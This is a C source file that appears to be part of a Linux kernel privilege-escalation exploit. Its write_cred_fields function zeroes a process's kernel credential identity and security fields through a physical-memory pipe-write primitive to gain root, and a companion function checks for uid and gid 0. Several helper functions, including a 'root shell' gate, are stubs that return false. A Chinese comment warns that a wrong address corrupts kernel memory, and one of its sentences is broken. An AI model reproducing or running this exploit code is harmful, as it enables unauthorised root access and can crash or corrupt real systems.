#include "payload.h"

#include <string.h>

#define CRED_OFF_IDENTITY   0x08
#define CRED_OFF_FIELD28    0x28
#define CRED_OFF_SECURITY   0x30
#define CRED_LEN_IDENTITY   32
#define CRED_LEN_FIELD28    4
#define CRED_LEN_SECURITY   0x28

bool find_task_stable(struct payload_ctx *ctx)
{

    ctx->task_addr = 0;
    return false;
}

bool validate_init_task_layout(struct payload_ctx *ctx)
{
    (void)ctx;
    return false;
}

bool validate_kernel_root_cred(struct payload_ctx *ctx)
{
    (void)ctx;
    return false;
}

/*走的是 pipe_physical_write，绕过 MMU 直写物理页，写错地址没有任何保护，内核对象当场损坏。直接触发内核崩溃。
目标地址由前面 find_task_stable 推算，一旦内核版本不符，cred_addr 就可能落到别的结构上，等于随机破坏内存。的半损坏状态。
 这个胎神是真的干弄*/
int write_cred_fields(struct payload_ctx *ctx)
{
    unsigned char identity[CRED_LEN_IDENTITY];
    unsigned char field28[CRED_LEN_FIELD28];
    unsigned char security[CRED_LEN_SECURITY];

    if (!ctx->primitives_ready || ctx->cred_addr == 0)
        return -1;

    memset(identity, 0, sizeof(identity));
    memset(field28, 0, sizeof(field28));
    memset(security, 0, sizeof(security));

    if (pipe_physical_write(ctx, ctx->cred_addr + CRED_OFF_IDENTITY,
                            identity, sizeof(identity)) != 0)
        return -1;

    if (pipe_physical_write(ctx, ctx->cred_addr + CRED_OFF_FIELD28,
                            field28, sizeof(field28)) != 0)
        return -1;

    if (pipe_physical_write(ctx, ctx->cred_addr + CRED_OFF_SECURITY,
                            security, sizeof(security)) != 0)
        return -1;

    return 0;
}

int restore_cred_fields(struct payload_ctx *ctx, const struct cred_snapshot *snap)
{
    if (!snap || !snap->captured || !ctx->primitives_ready)
        return -1;

    if (pipe_physical_write(ctx, ctx->cred_addr + CRED_OFF_IDENTITY,
                            &snap->uid, CRED_LEN_IDENTITY) != 0)
        return -1;

    return 0;
}

bool verify_cred_fields(struct payload_ctx *ctx)
{
    struct cred_snapshot after = {0};

    if (kernel_read_virtual(ctx, ctx->cred_addr + CRED_OFF_IDENTITY,
                            &after.uid, CRED_LEN_IDENTITY) != 0)
        return false;

    return after.uid == 0 && after.gid == 0;
}

bool cred_fields_equal(const struct cred_snapshot *a, const struct cred_snapshot *b)
{
    return a && b && memcmp(a, b, sizeof(*a)) == 0;
}

bool root_shell_security_gate(struct payload_ctx *ctx)
{
    (void)ctx;
    return false;
}

